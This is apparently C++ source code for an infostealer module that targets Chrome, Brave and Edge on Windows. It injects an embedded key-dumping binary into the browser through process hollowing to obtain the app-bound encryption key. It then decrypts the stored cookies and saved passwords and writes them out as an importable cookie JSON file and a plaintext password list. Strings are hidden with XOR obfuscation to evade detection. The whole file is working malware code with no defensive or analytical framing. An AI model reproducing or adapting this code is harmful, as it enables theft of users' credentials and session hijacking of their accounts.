#include "browser/browser_grabber.h"
#include <fstream>
#include <filesystem>
#include <string> 
#include <vector>
#include <windows.h>
#include <tlhelp32.h>
#include "report.h"
#include "xorstr.h"
#include "keydumper_bytes.h" 
#include "utils/utils.h"           
#include "utils/zc_utils.h"
#include "browser/browser_utils.h" 

namespace fs = std::filesystem;

// --- CONFIGS ---

BrowserGrabber::BrowserConfig chromeConf = {
    BrowserGrabber::Chrome,
    L"C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe",
    xorstr("Chrome"),
    zc_utils::getEnvVar("LOCALAPPDATA") + xorstr("\\Google\\Chrome\\User Data\\Default\\Network\\Cookies"),
    zc_utils::getEnvVar("LOCALAPPDATA") + xorstr("\\Google\\Chrome\\User Data\\Default\\Login Data")
};

BrowserGrabber::BrowserConfig braveConf = {
    BrowserGrabber::Brave,
    L"C:\\Program Files\\BraveSoftware\\Brave-Browser\\Application\\brave.exe",
    xorstr("Brave"),
    zc_utils::getEnvVar("LOCALAPPDATA") + xorstr("\\BraveSoftware\\Brave-Browser\\User Data\\Default\\Network\\Cookies"),
    zc_utils::getEnvVar("LOCALAPPDATA") + xorstr("\\BraveSoftware\\Brave-Browser\\User Data\\Default\\Login Data")
};

BrowserGrabber::BrowserConfig edgeConf = {
    BrowserGrabber::Edge,
    L"C:\\Program Files (x86)\\Microsoft\\Edge\\Application\\msedge.exe",
    xorstr("Edge"),
    zc_utils::getEnvVar("LOCALAPPDATA") + xorstr("\\Microsoft\\Edge\\User Data\\Default\\Network\\Cookies"),
    zc_utils::getEnvVar("LOCALAPPDATA") + xorstr("\\Microsoft\\Edge\\User Data\\Default\\Login Data")
};

// --- LOGIC ---

std::string copyToTemp(const std::string& sourcePath) {
    return copy_db_with_wal(sourcePath);
}

std::string json_escape_grabber(const std::string& s) {
    std::string output;
    for (unsigned char c : s) {
        switch (c) {
        case '\"': output += "\\\""; break;
        case '\\': output += "\\\\"; break;
        case '\b': output += "\\b"; break;
        case '\f': output += "\\f"; break;
        case '\n': output += "\\n"; break;
        case '\r': output += "\\r"; break;
        case '\t': output += "\\t"; break;
        default: if (c < 32) {}
               else { output += c; }
        }
    }
    return output;
}

void BrowserGrabber::grabAll(const std::string& basePath) {
    if (!decryptor::initSodium()) return;

    std::string browsersDir = basePath + xorstr("\\Browser");
    if (!fs::exists(browsersDir)) fs::create_directory(browsersDir);

    std::vector<BrowserConfig> browsers = { chromeConf, braveConf, edgeConf };

    for (const auto& browser : browsers) {
        std::wstring currentExePath = browser.exePath;

        if (browser.type == BrowserGrabber::Edge && !fs::exists(currentExePath)) {
            currentExePath = L"C:\\Program Files\\Microsoft\\Edge\\Application\\msedge.exe";
        }

        BrowserConfig activeConfig = browser;
        activeConfig.exePath = currentExePath;

        if (fs::exists(activeConfig.exePath)) {
            processBrowser(activeConfig, browsersDir, L"");
        }
    }
}

std::wstring BrowserGrabber::getKeyDumperPath(const std::string& basePath) { return L""; }

void BrowserGrabber::processBrowser(const BrowserConfig& config, const std::string& baseOutputDir, const std::wstring& unused) {
    bool cookiesExist = fs::exists(config.cookiesPath);
    bool passExist = fs::exists(config.passwordsPath);

    if (!cookiesExist && !passExist) return;

    std::string browserDir = baseOutputDir + "\\" + config.name;
    bool dirCreated = false;

    PBYTE payload = (PBYTE)keyDumperBinary;
    SIZE_T payloadSize = (SIZE_T)keyDumperBinary_len;

    if (!hollowing::hollow(config.exePath.c_str(), payload, payloadSize)) {
        return;
    }

    Sleep(3000);

    HANDLE pipe = comm::connectToPipe();
    if (pipe == INVALID_HANDLE_VALUE) return;

    PBYTE key = comm::readAppBoundKey(pipe);
    CloseHandle(pipe);

    if (!key) return;

    if (!dirCreated) {
        fs::create_directory(browserDir);
        dirCreated = true;
    }

    // --- Cookies (JSON Format) ---
    std::string tempCookies = copyToTemp(config.cookiesPath);

    if (!tempCookies.empty()) {
        auto reader = new CookieReader(tempCookies.c_str(), key);
        if (sqlite3_open(tempCookies.c_str(), &reader->database) == SQLITE_OK) {
            if (reader->prepare(queries::cookies)) {
                reader->populateCookies();

                if (!reader->cookies.empty()) {
                    ReportStats::addCookies(config.name, (int)reader->cookies.size());
                }

                std::ofstream cookieFile(browserDir + xorstr("\\Cookies.json"));
                if (cookieFile.is_open()) {
                    cookieFile << "[\n";
                    bool first = true;
                    for (auto& cookie : reader->cookies) {
                        if (!first) cookieFile << ",\n";
                        first = false;

                        std::string rawDomain = cookie->site;
                        if (!rawDomain.empty() && rawDomain[0] == '.') {
                            rawDomain = rawDomain.substr(1);
                        }
                        std::string calculatedUrl = xorstr("https://") + rawDomain + cookie->path;

                        cookieFile << "  {\n";
                        cookieFile << "    \"url\": \"" << json_escape_grabber(calculatedUrl) << "\",\n";
                        cookieFile << "    \"domain\": \"" << json_escape_grabber(cookie->site) << "\",\n";
                        cookieFile << "    \"name\": \"" << json_escape_grabber(cookie->name) << "\",\n";
                        cookieFile << "    \"path\": \"" << json_escape_grabber(cookie->path) << "\",\n";
                        cookieFile << "    \"value\": \"" << json_escape_grabber(cookie->cookie) << "\",\n";
                        cookieFile << "    \"hostOnly\": false,\n";
                        cookieFile << "    \"secure\": true,\n";
                        cookieFile << "    \"httpOnly\": false,\n";
                        cookieFile << "    \"sameSite\": \"no_restriction\",\n";
                        cookieFile << "    \"session\": false,\n";
                        cookieFile << "    \"expirationDate\": 1893456000\n";
                        cookieFile << "  }";
                    }
                    cookieFile << "\n]";
                    cookieFile.close();
                }
            }
        }
        delete reader;
        std::error_code ec;
        fs::remove_all(fs::path(tempCookies).parent_path(), ec);
    }

    // --- Passwords (Text Format) ---
    std::string tempPass = copyToTemp(config.passwordsPath);
    if (!tempPass.empty()) {
        auto reader = new PasswordReader(tempPass.c_str(), key);
        if (sqlite3_open(tempPass.c_str(), &reader->database) == SQLITE_OK) {
            if (reader->prepare(queries::passwords)) {
                reader->populatePasswords();
                std::ofstream passFile(browserDir + xorstr("\\Passwords.txt"));
                for (auto& pwd : reader->passwords) {
                    passFile << "Url: " << pwd->site << "\n"
                        << "User: " << pwd->name << "\n"
                        << "Pass: " << pwd->password << "\n"
                        << "================================\n";
                }
                passFile.close();
            }
        }
        delete reader;
        std::error_code ec;
        fs::remove_all(fs::path(tempPass).parent_path(), ec);
    }

    delete[] key;
}